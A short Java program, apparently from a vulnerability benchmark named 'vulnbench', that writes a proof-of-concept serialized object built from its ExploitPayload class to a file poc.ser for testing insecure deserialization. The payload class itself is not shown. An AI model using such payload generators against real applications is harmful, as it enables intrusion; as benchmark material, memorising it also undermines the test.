import java.io.ObjectOutputStream;
import java.nio.file.Files;
import java.nio.file.Path;
import vulnbench.deser.ExploitPayload;

public class GenPoc {
    public static void main(String[] args) throws Exception {
        try (ObjectOutputStream out = new ObjectOutputStream(Files.newOutputStream(Path.of("poc.ser")))) {
            out.writeObject(new ExploitPayload("pwned"));
        }
    }
}
